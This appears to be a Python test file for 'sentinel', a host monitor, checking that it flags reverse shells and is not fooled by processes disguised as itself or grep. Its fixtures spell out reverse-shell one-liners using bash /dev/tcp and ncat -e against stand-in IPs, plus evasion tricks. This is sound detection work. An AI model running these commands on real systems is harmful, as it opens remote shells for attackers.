"""La comprobación de shell inversa corre en cada pasada del monitor, no solo en el informe del equipo."""
import shutil
import socket
import subprocess
import unittest
from unittest import mock

from helpers import Env, core
from sentinel import equipo, hostcheck, plataforma

BASE = {"listeners": {}, "usb": [], "modules": [], "accounts": {"users": [], "uid0": [], "empty": []}}
PUERTO_443 = "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"


def _sin_nada(indicios):
    """Todo lo demás de la pasada en blanco, y estos indicios de shell inversa."""
    return [mock.patch.object(hostcheck, "listeners", return_value={}), mock.patch.object(hostcheck, "accounts", return_value=BASE["accounts"]),
            mock.patch.object(hostcheck, "proc_scan", return_value=[]), mock.patch.object(hostcheck, "input_readers", return_value=[]),
            mock.patch.object(hostcheck, "suspicious_connections", return_value=[]), mock.patch.object(hostcheck, "usb_devices", return_value=[]),
            mock.patch.object(hostcheck, "kernel_modules", return_value=[]), mock.patch.object(equipo, "indicios_shell_reversa", return_value=indicios)]


def pasada(e, indicios):
    hc = hostcheck.HostCheck(e.cfg, e.alerter, e.allow)
    core.atomic_write_json(hc.path, BASE)
    ps = _sin_nada(indicios)
    for p in ps:
        p.start()
    try:
        return [(ev.kind, ev.sev, ev.msg) for ev in hc.run()]
    finally:
        for p in ps:
            p.stop()


class MonitorTests(unittest.TestCase):
    def test_la_pasada_avisa_una_shell_inversa_hacia_el_puerto_443(self):
        e = Env()
        try:
            r = pasada(e, [("4242", "bash", f"Línea de comandos con patrón de shell reversa: PID 4242 (bash); comando: {PUERTO_443}")])
            self.assertEqual([(k, s) for k, s, _ in r], [("shell_reversa", "high")])
        finally:
            e.close()

    def test_la_misma_shell_no_avisa_en_cada_pasada(self):
        e = Env()
        try:
            ind = [("4242", "bash", "texto")]
            self.assertEqual(len(pasada(e, ind)), 1)
            self.assertEqual(pasada(e, ind), [])
            self.assertEqual(len(pasada(e, [("4243", "bash", "texto")])), 1)       # otra shell, otro aviso
        finally:
            e.close()

    def test_se_pasa_la_lista_de_programas_permitidos(self):
        e = Env()
        try:
            hc = hostcheck.HostCheck(e.cfg, e.alerter, e.allow)
            core.atomic_write_json(hc.path, BASE)
            ps = _sin_nada([])
            for p in ps:
                p.start()
            try:
                hc.run()
                equipo.indicios_shell_reversa.assert_called_once_with(e.allow.procs)
            finally:
                for p in ps:
                    p.stop()
        finally:
            e.close()

    def test_se_puede_apagar(self):
        e = Env()
        try:
            e.cfg.set("hostcheck", "shell_reversa", "false")
            self.assertEqual(pasada(e, [("1", "bash", "x")]), [])
        finally:
            e.close()


class PorLineasTests(unittest.TestCase):
    """Lo que ve el monitor en macOS: la lista de `ps`."""

    def test_puerto_comun_se_detecta_por_el_patron_y_no_por_el_puerto(self):
        r = list(equipo.indicios_en_lineas([("10", "bash", PUERTO_443)]))
        self.assertEqual([(p, c) for p, c, _ in r], [("10", "bash")])

    def test_herramientas_programas_omitidos_y_destinos_locales(self):
        procs = [("11", "ncat", "ncat 203.0.113.9 443 -e /bin/sh"), ("12", "bash", "bash -c exec 3<>/dev/tcp/127.0.0.1/80")]
        self.assertEqual([p for p, _, _ in equipo.indicios_en_lineas(procs)], ["11"])
        self.assertEqual(list(equipo.indicios_en_lineas(procs, {"ncat"})), [])

    REVERSA = "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"
    LANZADOR = "/usr/bin/python3 -I -u -c import sys; sys.path.insert(0, sys.argv[1]); sys.argv[0] = 'sentinel'; from sentinel.cli import main; sys.exit(main(sys.argv[2:])) /opt/sentinel monitor"

    def avisos(self, procs, rutas, uid="0"):
        """Pasa la lista por indicios_en_lineas con rutas reales simuladas (pid -> ruta) y el uid que diría `ps`."""
        with mock.patch.object(equipo.procmac, "ruta_real", side_effect=lambda pid: rutas.get(str(pid))), mock.patch.object(equipo.core, "run", return_value=(0, uid + "\n")):
            return [p for p, _, _ in equipo.indicios_en_lineas(procs)]

    def test_nombrar_sentinel_o_grep_no_esconde_una_shell_reversa(self):
        procs = [("20", "bash", f"bash -c '{self.REVERSA}' sentinel"), ("21", "bash", f"bash -c '{self.REVERSA}' x grep y"), ("22", "bash", f"bash -c '{self.REVERSA}' sentinel monitor -m sentinel")]
        rutas = {"20": "/bin/bash", "21": "/bin/bash", "22": "/bin/bash"}
        self.assertEqual(self.avisos(procs, rutas), ["20", "21", "22"])
        self.assertEqual(self.avisos(procs, {}), ["20", "21", "22"])         # sin ruta real no se salta nada

    def test_el_sentinel_real_y_un_grep_real_no_avisan(self):
        procs = [("30", "python3", self.LANZADOR + " /dev/tcp/1.2.3.4/4444"), ("31", "grep", "grep -r /dev/tcp/1.2.3.4/4444 /var/log")]
        rutas = {"30": "/usr/bin/python3", "31": "/usr/bin/grep"}
        self.assertEqual(self.avisos(procs, rutas), [])

    def test_sentinel_falso_avisa(self):
        procs = [("40", "python3", self.LANZADOR + " /dev/tcp/1.2.3.4/4444")]
        self.assertEqual(self.avisos(procs, {"40": "/usr/bin/python3"}, uid="501"), ["40"])                       # no corre como root
        self.assertEqual(self.avisos(procs, {"40": "/tmp/bash"}), ["40"])                                           # el programa real no es Python
        falso = [("41", "python3", "python3 -c import os; from sentinel.cli import main; os.system('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1')")]
        self.assertEqual(self.avisos(falso, {"41": "/usr/bin/python3"}), ["41"])
        disfrazado = [("42", "grep", f"grep -q x; {self.REVERSA}")]
        self.assertEqual(self.avisos(disfrazado, {"42": "/tmp/malo"}), ["42"])                                      # se llama grep pero no lo es

    def test_sin_proc_se_usa_ps(self):
        with mock.patch.object(plataforma, "tiene_proc", return_value=False), mock.patch.object(equipo, "lineas_ps", return_value=iter([("10", "bash", PUERTO_443)])):
            self.assertEqual([p for p, _, _ in equipo.indicios_shell_reversa()], ["10"])


@unittest.skipUnless(plataforma.tiene_proc() and shutil.which("bash"), "necesita /proc y bash")
class ProcesoRealTests(unittest.TestCase):
    def test_consola_con_socket_tcp_como_entrada(self):
        srv = socket.socket(); srv.bind(("127.0.0.1", 0)); srv.listen(1)
        cli = socket.create_connection(srv.getsockname())
        conn, _ = srv.accept()
        p = subprocess.Popen(["bash", "-c", "sleep 30; :"], stdin=cli, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.addCleanup(lambda: (p.kill(), p.wait(), cli.close(), conn.close(), srv.close()))
        self.assertIn(str(p.pid), [pid for pid, _, _ in equipo.indicios_shell_reversa()])
        self.assertEqual([x for x, _, _ in equipo.indicios_shell_reversa({"bash"}) if x == str(p.pid)], [])


if __name__ == "__main__":
    unittest.main()
